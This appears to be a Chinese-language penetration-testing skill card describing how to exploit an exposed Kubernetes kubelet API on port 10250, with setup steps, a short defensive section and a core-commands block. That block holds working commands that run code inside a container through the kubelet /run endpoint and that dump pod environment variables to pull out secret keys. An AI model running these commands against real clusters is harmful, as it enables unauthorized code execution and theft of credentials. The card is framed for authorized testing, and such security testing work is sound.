---
title: "Kubernetes：Kubelet API 面（利用）"
severity: medium
product: ""
versions: ""
ports: ""
keywords: "kubernetes,kubelet,api,利用,next-gen,cloud,k8s-kubelet-api-attack,md,｜云安全·攻击利用阶段｜10250,只读端点暴露,pod,环境变量与,exec,通道,——,利用手法"
entry: "- 命令输出与预期一致（exit=0 / 返回数据结构完整）"
verified: false
sources: "HACKSEEK · next-gen/cloud/k8s-kubelet-api-attack.md"
---

# Kubernetes：Kubelet API 面（利用）

> 域：云安全 · 阶段：攻击利用 · 难度：进阶
> 定位：10250 只读端点暴露 pod 环境变量与 exec 通道 —— 利用手法

## 目标与场景
基于侦察结果实施最小化利用验证，每步留证据（命令+输出），不破坏业务。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
curl -sk -XPOST "https://NODE:10250/run/ns/pod/ctr" -d 'cmd=id'  # exec API(需匿名写权限)
# /pods 泄露 env：扫描密钥字段
curl -sk https://NODE:10250/pods | python -c 'import json,sys; [print(e["name"],e["value"][:60]) for p in json.load(sys.stdin)["items"] for c in p["spec"]["containers"] for e in (c.get("env") or []) if "KEY" in e["name"].upper()]'
```

## 验证方法
- 命令输出与预期一致（exit=0 / 返回数据结构完整）
- 把关键输出原文贴进测试记录，标注时间与来源

## 常见失败与修正
- 命令权限不足时先确认身份与角色边界，再申请授权扩面

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：k8s
- 用 skill_search 检索：kubelet-api
- 用 skill_search 检索：利用
